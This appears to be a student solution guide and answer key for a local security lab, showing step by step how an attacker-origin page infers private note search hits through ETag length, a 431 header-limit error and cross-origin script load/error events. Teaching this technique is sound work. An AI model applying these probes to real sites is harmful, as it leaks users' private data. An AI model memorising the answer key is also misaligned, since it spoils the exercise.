# CP1: Private Note Search Solution

This is a step-by-step solution guide for students who cannot solve CP1 from the main mission brief.

## Objective

Infer whether a private MangaVault note search has a match without reading private note contents as final proof.

## Prerequisites

- Victim app: `http://localhost:5006`
- Attacker harness: `http://localhost:5106`
- CP1 warm-up observer: `http://localhost:5006/observer/cache-trace`
- Browser DevTools or Burp Suite

## Step-by-Step Solution

### Step 1 - Open the private search hit candidate

#### Request

```http
GET /me/notes/search?q=alpha HTTP/1.1
Host: localhost:5006
```

#### Expected Response

```http
HTTP/1.1 200 OK
Cache-Control: private, max-age=0, must-revalidate
ETag: W/"1000-..."
Content-Type: text/html; charset=utf-8
```

The body is a normal MangaVault Private Notes search page. The exact ETag digest suffix after `1000-` is generated.

#### Reason

`alpha` is seeded inside the private note. This request is warm-up evidence: it shows that a private search result can influence response metadata. The `ETag` matters because the browser can store it and later reflect it through `If-None-Match` during revalidation.

### Step 2 - Revalidate the hit candidate

#### Request

Copy the exact ETag from Step 1 and send it back:

```http
GET /me/notes/search?q=alpha HTTP/1.1
Host: localhost:5006
If-None-Match: W/"1000-..."
```

#### Expected Response

```http
HTTP/1.1 304 Not Modified
Cache-Control: private, max-age=0, must-revalidate
ETag: W/"1000-..."
```

#### Reason

`If-None-Match` appears because the browser revalidates cached private content. `Cache-Control: private, max-age=0, must-revalidate` still allows the user's own browser cache to store and revalidate the response; it only blocks shared-cache reuse. This is why insecure private metadata can become part of a later request.

### Step 3 - Open the private search miss candidate

#### Request

```http
GET /me/notes/search?q=missing HTTP/1.1
Host: localhost:5006
```

#### Expected Response

```http
HTTP/1.1 200 OK
Cache-Control: private, max-age=0, must-revalidate
ETag: W/"fff-..."
Content-Type: text/html; charset=utf-8
```

The body is a normal MangaVault search page with no matching private note. The exact ETag digest suffix after `fff-` is generated.

#### Reason

`missing` is not present in the private note. The miss branch has a shorter validator shape than the hit branch. This proves that hit and miss produce distinguishable metadata, but direct header inspection is still warm-up evidence only.

### Step 4 - Check the CP1 warm-up observer

#### Request

```http
GET /observer/cache-trace HTTP/1.1
Host: localhost:5006
```

#### Expected Response

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8
```

The page may show buckets such as:

```text
ETag present
Cache policy
If-None-Match present
Content length bucket
```

It must not show the exact validator, exact length, hit answer, or attacker answer.

#### Reason

The observer helps explain the mechanism before the challenge. It is not exploit proof because it is a same-origin warm-up tool, not an attacker-origin observation.

### Step 5 - Run the attacker-origin hit probe

#### Request

Open the attacker harness:

```http
GET / HTTP/1.1
Host: localhost:5106
```

Then select `CP1 private note search`, enter `alpha`, and run the probe. The internal reference route loaded by the browser is:

```http
GET /private/probe.js?guard=etag-length&surface=search&value=alpha HTTP/1.1
Host: localhost:5006
```

#### Expected Response

The attacker page should show:

```text
Probe Setup
Surface: CP1 private note search
Challenge: alpha
Victim route: /me/notes/search?q=alpha

Browser Action
A cross-origin script probe was created from attacker origin.
Primitive: script load probe.

Attacker Visibility
Can observe: load, error, timeout, timing bucket
Cannot observe: response body, response headers, HTTP status, ETag, Content-Length

Attacker callback: script.onerror
Raw browser event: event.type = error
Original victim response: unavailable to attacker page
Repeated observation: 5/5 probes produced the same message.
Meaning: stable error callback. Compare with another challenge value.

Probe 1 | script.onerror | event.type = error | unavailable
Probe 2 | script.onerror | event.type = error | unavailable
Probe 3 | script.onerror | event.type = error | unavailable
Probe 4 | script.onerror | event.type = error | unavailable
Probe 5 | script.onerror | event.type = error | unavailable

Interpretation Prompt
This value consistently reaches one distinguishable branch.
This alone does not reveal hit/miss. Compare with another challenge value.

Comparison support
value | behavior | stability | student note
alpha | stable error event | 5/5 | compare with another value
```

The internal reference revalidation for the hit branch reaches the lab header-boundary behavior and returns `431 Request Header Fields Too Large`.

#### Reason

The attacker origin cannot read victim headers, status, or body. It can only observe whether the cross-origin script element fires `script.onload`, `script.onerror`, or no callback before timeout. The hit branch creates the longer validator; on revalidation that crosses the local lab boundary, so the browser fires `script.onerror`.

### Step 6 - Run the attacker-origin miss probe

#### Request

Use the attacker harness again, select `CP1 private note search`, enter `missing`, and run the probe. The internal reference route loaded by the browser is:

```http
GET /private/probe.js?guard=etag-length&surface=search&value=missing HTTP/1.1
Host: localhost:5006
```

#### Expected Response

The attacker page should show:

```text
Probe Setup
Surface: CP1 private note search
Challenge: missing
Victim route: /me/notes/search?q=missing

Browser Action
A cross-origin script probe was created from attacker origin.
Primitive: script load probe.

Attacker Visibility
Can observe: load, error, timeout, timing bucket
Cannot observe: response body, response headers, HTTP status, ETag, Content-Length

Attacker callback: script.onload
Raw browser event: event.type = load
Original victim response: unavailable to attacker page
Repeated observation: 5/5 probes produced the same message.
Meaning: stable load callback. Compare with another challenge value.

Probe 1 | script.onload | event.type = load | unavailable
Probe 2 | script.onload | event.type = load | unavailable
Probe 3 | script.onload | event.type = load | unavailable
Probe 4 | script.onload | event.type = load | unavailable
Probe 5 | script.onload | event.type = load | unavailable

Interpretation Prompt
This value consistently reaches a distinguishable branch.
This alone does not reveal hit/miss. Compare with another challenge value.

Comparison support
value | behavior | stability | student note
missing | stable load event | 5/5 | compare with another value
```

The internal reference revalidation for the miss branch returns `304 Not Modified`, so the browser can reuse the cached script and fires `script.onload`.

#### Reason

The miss branch has the shorter validator and does not cross the local boundary. A stable load event is the browser-visible behavior for that branch.

### Step 7 - Decide the CP1 answer

#### Request

No new HTTP request is required. Use the repeated attacker-origin results from Step 5 and Step 6.

#### Expected Response

```text
alpha -> stable error event
missing -> stable load event
```

If either value produces mixed observations, record `unstable`.

#### Reason

The final proof is the repeated browser event pattern, not direct victim metadata. `stable error event` is the proof for the search-hit branch in this lab, and `stable load event` is the proof for the search-miss branch.

## Expected Answer

- `alpha` is a private note search hit.
- `missing` is a private note search miss.
- Hit branch produces the longer ETag and reaches the local header-boundary behavior.
- Miss branch produces the shorter ETag and revalidates normally.
- `stable error event` maps to hit.
- `stable load event` maps to miss.
- If repeated observations disagree, the answer is `unstable`.

## Validation

Reference command validation:

```bash
./tests/test_checkpoints.sh
```

Internal reference routes:

```text
/private/probe.js?surface=search&value=alpha
/private/probe.js?surface=search&value=missing
```

## Evidence Checklist

- Warm-up metadata notes for both search values.
- Optional observer notes showing only metadata buckets.
- Attacker-origin output for both values.
- Stable browser behavior or `unstable`.
- One bounded hit/miss inference.
- Explanation that no note body or private response header was read by the attacker origin.

## Common Failure Cases

- Putting the path in the `Host` header.
- Using DevTools or Burp headers as final proof.
- Reporting a result from fewer than five observations.
- Treating mixed observations as stable.
- Expecting the victim UI to display cache metadata.
